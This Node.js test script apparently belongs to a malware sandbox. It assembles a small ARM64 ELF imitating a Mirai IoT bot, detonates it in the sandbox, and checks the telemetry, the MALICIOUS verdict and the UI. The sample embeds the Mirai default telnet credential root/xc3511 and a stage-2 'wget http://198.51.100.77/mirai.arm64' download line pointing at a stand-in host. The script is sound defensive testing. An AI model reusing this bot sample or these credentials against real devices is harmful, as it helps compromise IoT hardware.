#!/usr/bin/env node
/**
 * Wave 49 Live Verification: Real Cross-Arch AArch64 IoT ELF Execution & Botnet Telemetry
 * 1. Builds a self-contained static 64-bit ARM64 ELF executable (`arm64_iot_bot.elf`)
 *    that prints `ARM64_IOT_BEACON`, connects to `198.51.100.77:23`, authenticates
 *    against BusyBox Telnet trap (`root` / `xc3511`), and issues a stage-2 wget command.
 * 2. Detonates `arm64_iot_bot.elf` with `os_profile=linux_arm64` against live Alpine KVM.
 * 3. Verifies `qemu_user_emulators`, `arch:arm64` + `emulation:qemu_user` tags, live `strace`
 *    syscalls, `TelnetTrapServer` Mirai credential & stage-2 URL capture, `MALICIOUS`
 *    verdict, and live Playwright Cockpit UI rendering with zero console/page/5xx errors.
 */

const fs = require('fs');

let chromium;
for (const modPath of [
  '/home/kripy/.claude/skills/playwright-skill/node_modules/playwright',
  '/home/kripy/.local/share/mise/installs/npm-playwright/latest/node_modules/playwright',
]) {
  if (fs.existsSync(modPath)) {
    ({ chromium } = require(modPath));
    break;
  }
}
if (!chromium) ({ chromium } = require('playwright'));

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8049';
const SECRETS_FILE = process.env.MALVIM_SECRETS_FILE || '/tmp/wave49_secrets.env';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/e36d59a0-8b3c-428a-bc79-acbabd56891b';

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const assert = (cond, msg) => {
  if (!cond) throw new Error(`ASSERTION FAILED: ${msg}`);
};

function readSecrets() {
  assert(fs.existsSync(SECRETS_FILE), `Missing secrets file: ${SECRETS_FILE}`);
  const out = {};
  for (const line of fs.readFileSync(SECRETS_FILE, 'utf-8').split(/\r?\n/)) {
    if (!line || line.startsWith('#') || !line.includes('=')) continue;
    const i = line.indexOf('=');
    out[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  return out;
}

function buildStaticArm64MiraiElf() {
  // Valid 64-byte Elf64_Ehdr + 56-byte Elf64_Phdr (PT_LOAD RWX @ 0x400000, entry 0x400078)
  const codeHex =
    '080880d2200080d2e1060010220280d2010000d4c81880d2400080d2210080d2' +
    '020080d2010000d4f30300aa681980d2e00313aae1070010020280d2010000d4' +
    'e80780d2e00313aac1070010022080d2010000d4080880d2e00313aac1040030' +
    'a20080d2010000d4e80780d2e00313aa81060010020880d2010000d4080880d2' +
    'e00313aaa1030050e20080d2010000d4e80780d2e00313aa41050010020880d2' +
    '010000d4080880d2e00313aaa1020030620580d2010000d4e80780d2e00313aa' +
    '01040010021080d2010000d4280780d2e00313aa010000d4a80b80d2000080d2' +
    '010000d4';
  const stringsBuf = Buffer.from(
    'ARM64_IOT_BEACON\nroot\nxc3511\nwget http://198.51.100.77/mirai.arm64 -O m\n',
    'ascii'
  );
  // Align to 8-byte boundary after .text instructions (220 bytes code + 72 bytes strings = 292 -> 296 with 4-byte nop)
  const alignNop = Buffer.from('1f2003d5', 'hex');
  const sockaddr = Buffer.from('02000017c633644d0000000000000000', 'hex'); // AF_INET, port 23, 198.51.100.77
  const bssPad = Buffer.alloc(264, 0);

  const textSection = Buffer.concat([
    Buffer.from(codeHex, 'hex'),
    stringsBuf,
    alignNop,
    sockaddr,
    bssPad,
  ]);

  const totalSize = 120 + textSection.length;
  const ehdr = Buffer.alloc(64, 0);
  Buffer.from('\x7fELF').copy(ehdr, 0);
  ehdr[4] = 2; // EI_CLASS = 64-bit
  ehdr[5] = 1; // EI_DATA = little endian
  ehdr[6] = 1; // EI_VERSION
  ehdr.writeUInt16LE(2, 16); // ET_EXEC
  ehdr.writeUInt16LE(183, 18); // EM_AARCH64 (0xB7)
  ehdr.writeUInt32LE(1, 20); // EV_CURRENT
  ehdr.writeBigUInt64LE(0x400078n, 24); // e_entry
  ehdr.writeBigUInt64LE(64n, 32); // e_phoff
  ehdr.writeUInt16LE(64, 52); // e_ehsize
  ehdr.writeUInt16LE(56, 54); // e_phentsize
  ehdr.writeUInt16LE(1, 56); // e_phnum

  const phdr = Buffer.alloc(56, 0);
  phdr.writeUInt32LE(1, 0); // PT_LOAD
  phdr.writeUInt32LE(7, 4); // PF_R | PF_W | PF_X
  phdr.writeBigUInt64LE(0n, 8); // p_offset
  phdr.writeBigUInt64LE(0x400000n, 16); // p_vaddr
  phdr.writeBigUInt64LE(0x400000n, 24); // p_paddr
  phdr.writeBigUInt64LE(BigInt(totalSize), 32); // p_filesz
  phdr.writeBigUInt64LE(BigInt(totalSize + 256), 40); // p_memsz
  phdr.writeBigUInt64LE(0x1000n, 48); // p_align

  return Buffer.concat([ehdr, phdr, textSection]);
}

async function waitAgentReady(cookie, sid, timeoutMs = 95000) {
  const end = Date.now() + timeoutMs;
  while (Date.now() < end) {
    const r = await fetch(`${BASE_URL}/api/v1/sessions/${sid}/events/history`, {
      headers: { Cookie: cookie },
    });
    if (r.ok) {
      const data = await r.json();
      const events = Array.isArray(data) ? data : data.events || [];
      if (events.some((e) => e.action === 'ready' || (e.tags || []).includes('agent:ready'))) {
        return events;
      }
    }
    await sleep(600);
  }
  throw new Error(`agent:ready timeout on ${sid}`);
}

async function main() {
  const secrets = readSecrets();
  const apiKey = secrets.MALVIM_ADMIN_API_KEY;
  assert(apiKey, 'MALVIM_ADMIN_API_KEY missing');

  const tokResp = await fetch(`${BASE_URL}/api/v1/system/token`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ api_key: apiKey }),
  });
  assert(tokResp.status === 200, `Token exchange failed: ${tokResp.status}`);
  const rawSetCookie = tokResp.headers.get('set-cookie') || '';
  const m = rawSetCookie.match(/openware_access_token=([^;]+)/);
  assert(m, 'Missing openware_access_token HttpOnly cookie');
  const cookieHeader = `openware_access_token=${m[1]}`;

  const arm64Elf = buildStaticArm64MiraiElf();
  const fd = new FormData();
  fd.append('file', new Blob([arm64Elf], { type: 'application/octet-stream' }), 'arm64_iot_bot.elf');
  fd.append('os_profile', 'linux_arm64');
  fd.append('timeout_sec', '180');

  const detResp = await fetch(`${BASE_URL}/api/v1/sessions/detonate`, {
    method: 'POST',
    headers: { Cookie: cookieHeader },
    body: fd,
  });
  const detBodyText = await detResp.text();
  assert(detResp.status === 201, `Detonate status ${detResp.status}: ${detBodyText}`);
  const detData = JSON.parse(detBodyText);
  const sid = detData.session_id;
  assert(sid && detData.os_profile === 'linux_arm64', `Unexpected detonate payload: ${JSON.stringify(detData)}`);
  console.log(`[+] Created live linux_arm64 session: ${sid}`);

  let botnetRep = null;
  let events = [];
  let netData = null;
  let verdict = null;

  try {
    await waitAgentReady(cookieHeader, sid);

    const end = Date.now() + 25000;
    while (Date.now() < end) {
      const [evR, botR] = await Promise.all([
        fetch(`${BASE_URL}/api/v1/sessions/${sid}/events/history`, { headers: { Cookie: cookieHeader } }),
        fetch(`${BASE_URL}/api/v1/sessions/${sid}/botnet/telemetry`, { headers: { Cookie: cookieHeader } }),
      ]);
      const evJson = await evR.json();
      events = Array.isArray(evJson) ? evJson : evJson.events || [];
      botnetRep = await botR.json();

      const hasTermBanner = events.some((e) => (e.details?.stdout || '').includes('ARM64_IOT_BEACON'));
      const hasStage2 = (botnetRep.stage2_urls || []).some((u) => u.includes('mirai.arm64'));
      if (hasTermBanner && hasStage2) break;
      await sleep(700);
    }

    const readyEv = events.find((e) => e.action === 'ready');
    const emus = readyEv?.target?.details?.qemu_user_emulators || {};
    console.log('[+] Guest qemu_user_emulators:', JSON.stringify(emus));
    assert(emus.arm64 && emus.mipsel && emus.arm && emus.mips && emus.x86, `Missing guest qemu-user binaries: ${JSON.stringify(emus)}`);

    const sampleRoot = events.find((e) => (e.tags || []).includes('sample_root'));
    assert(sampleRoot, 'Missing sample_root event');
    assert((sampleRoot.tags || []).includes('arch:arm64'), `Missing arch:arm64 tag on sample_root: ${JSON.stringify(sampleRoot.tags)}`);
    assert((sampleRoot.tags || []).includes('emulation:qemu_user'), `Missing emulation:qemu_user tag: ${JSON.stringify(sampleRoot.tags)}`);

    const termText = events
      .filter((e) => e.category === 'terminal')
      .map((e) => e.details?.stdout || '')
      .join('');
    assert(termText.includes('ARM64_IOT_BEACON'), `AArch64 stdout missing! Got: ${termText}`);

    const straceConnect = events.find(
      (e) => (e.source === 'strace' || (e.tags || []).includes('syscall:strace')) && e.action === 'connect'
    );
    assert(straceConnect, 'Missing live strace connect() syscall from qemu-aarch64 execution');

    console.log('[+] Botnet telemetry:', JSON.stringify(botnetRep.summary));
    assert(botnetRep.botnet_family === 'Mirai', `Expected Mirai, got ${botnetRep.botnet_family}`);
    assert((botnetRep.summary?.known_mirai_attempts || 0) >= 1, 'Expected known_mirai_attempts >= 1');
    assert(
      (botnetRep.stage2_urls || []).some((u) => u.includes('http://198.51.100.77/mirai.arm64')),
      `Missing stage2 URL in botnet report: ${JSON.stringify(botnetRep.stage2_urls)}`
    );

    const [netR, verdR] = await Promise.all([
      fetch(`${BASE_URL}/api/v1/sessions/${sid}/network`, { headers: { Cookie: cookieHeader } }),
      fetch(`${BASE_URL}/api/v1/sessions/${sid}/verdict`, { headers: { Cookie: cookieHeader } }),
    ]);
    netData = await netR.json();
    verdict = await verdR.json();
    console.log('[+] Verdict:', JSON.stringify({ verdict: verdict.verdict, score: verdict.score }));
    assert(verdict.verdict === 'MALICIOUS', `Expected MALICIOUS verdict, got ${JSON.stringify(verdict)}`);

    // Launch Playwright UI audit
    const browser = await chromium.launch({
      executablePath: '/usr/bin/chromium',
      headless: true,
      args: ['--no-sandbox', '--disable-gpu'],
    });
    const ctx = await browser.newContext({ viewport: { width: 1440, height: 900 } });
    await ctx.addCookies([
      {
        name: 'openware_access_token',
        value: m[1],
        url: BASE_URL,
        httpOnly: true,
        sameSite: 'Lax',
      },
    ]);
    const page = await ctx.newPage();
    const consoleErrors = [];
    const pageErrors = [];
    const server5xx = [];
    page.on('console', (msg) => {
      if (msg.type() === 'error') consoleErrors.push(msg.text());
    });
    page.on('pageerror', (err) => pageErrors.push(String(err)));
    page.on('response', (r) => {
      if (r.status() >= 500) server5xx.push(`${r.status()} ${r.url()}`);
    });

    await page.goto(`${BASE_URL}/sandbox?session=${sid}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('text=arm64_iot_bot.elf', { timeout: 15000 });
    await sleep(1500);
    await page.screenshot({ path: `${ARTIFACTS_DIR}/wave49_arm64_iot_live.png` });
    assert(consoleErrors.length === 0, `Console errors: ${consoleErrors.join('; ')}`);
    assert(pageErrors.length === 0, `Page errors: ${pageErrors.join('; ')}`);
    assert(server5xx.length === 0, `Server 5xx errors: ${server5xx.join('; ')}`);
    await browser.close();

    console.log('ALL WAVE 49 LIVE CROSS-ARCH ARM64 CHECKS PASSED!');
  } finally {
    await fetch(`${BASE_URL}/api/v1/sessions/${sid}/terminate`, {
      method: 'POST',
      headers: { Cookie: cookieHeader },
    }).catch(() => {});
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
